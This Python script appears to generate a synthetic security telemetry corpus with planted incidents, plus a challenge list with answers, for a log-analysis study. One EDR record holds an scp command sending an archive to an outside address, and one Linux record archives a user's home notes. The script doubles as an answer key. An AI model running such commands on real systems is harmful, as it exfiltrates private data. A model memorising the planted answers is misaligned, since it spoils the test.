"""Eight fictional sources and challenges whose answers are planted, in the format of the study.

Every address is from the ranges reserved for documentation and every name is invented.
"""
from __future__ import annotations

import json
import random
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent / "challenge_replay"))
from telemetry import FAMILIES, Corpus, Record  # noqa: E402

RECORDS = 60
PEOPLE = ("ana.lima", "bruno.reis", "carla.dias", "davi.melo", "elisa.nunes")
STATIONS = ("estacao-01", "estacao-02", "estacao-03", "servidor-arquivos")
START = 1_700_000_000
DAY = 86_400
ATTACKER, SCANNER = "198.51.100.7", "203.0.113.9"


def _base(rng: random.Random, source: int, index: int) -> Record:
    return {"Start Time": str(START + source * 30 * DAY + index * 60),
            "Source IP": f"192.0.2.{10 * source + rng.randrange(1, 9)}",
            "Destination IP": f"192.0.2.{200 + source}",
            "Username": rng.choice(PEOPLE), "Log Source": f"sensor-{source:02d}",
            "Event Name": "Rotina", "Command": "", "Bytes": rng.randrange(100, 900)}


def corpus(seed: int = 1) -> Corpus:
    rng = random.Random(seed)
    data = {family: [_base(rng, source, i) for i in range(RECORDS)]
            for source, family in enumerate(FAMILIES, 1)}
    for record in data["firewall"][:25]:                     # one address dominates the denials
        record.update({"Event Name": "Negado", "Source IP": ATTACKER})
    for record in data["ips"][5:20]:                     # and reappears in a second source
        record.update({"Event Name": "Varredura", "Source IP": ATTACKER})
    for i, record in enumerate(data["edr"]):
        record.update({"Machine Identifier (custom)": STATIONS[i % 3],
                       "File Name (custom)": "explorer.exe", "Process ID (custom)": 100 + i,
                       "Parent Image File Name (custom)": "winlogon.exe",
                       "Parent Command Line (custom)": "winlogon.exe",
                       "Grandparent Image File Name (custom)": "N/A",
                       "Grandparent Command Line (custom)": "N/A"})
    data["edr"][40].update({"Event Name": "Cópia remota", "Username": "carla.dias",
                            "Command": f"scp dados.zip carla.dias@{SCANNER}:/tmp"})
    data["linux"][59].update({"Event Name": "Login", "Username": "davi.melo"})
    # The same person, written with a domain and in capitals by another source.
    data["utm"][10]["Username"] = "EMPRESA\\ANA.LIMA"
    # Escapes the treatment on purpose: the directory name is in no identity field.
    data["linux"][30]["Command"] = "tar czf /tmp/a.tgz /home/fabio.prado/notas"
    return data


def challenges() -> list[dict]:
    def item(name, family, kind, select, pick, answer, **where):
        return {"id": name, "family": family, "kind": kind, "select": select, "pick": pick,
                "answer": answer, "where": {"Event Name": f"^{where['event']}$"}}
    return [
        item("origem-das-negacoes", "firewall", "identity", "Source IP", "top", ATTACKER, event="Negado"),
        item("origem-da-varredura", "ips", "identity", "Source IP", "distinct", ATTACKER, event="Varredura"),
        item("conta-que-copiou", "edr", "identity", "Username", "distinct", "carla.dias", event="Cópia remota"),
        item("ultimo-login", "linux", "identity", "Username", "last", "davi.melo", event="Login"),
        item("estacoes-observadas", "edr", "identity", "Machine Identifier (custom)", "count", "3", event="Rotina"),
        item("processo", "edr", "technical", "File Name (custom)", "top", "explorer.exe", event="Rotina"),
    ]


def write(directory: Path) -> None:
    telemetry = directory / "telemetry"
    telemetry.mkdir(parents=True)
    for family, records in corpus().items():
        (telemetry / FAMILIES[family]).write_text(
            json.dumps(records, ensure_ascii=False, indent=1) + "\n", "utf-8")
    (directory / "challenges.json").write_text(
        json.dumps(challenges(), ensure_ascii=False, indent=1) + "\n", "utf-8")


if __name__ == "__main__":
    write(Path(sys.argv[1]))
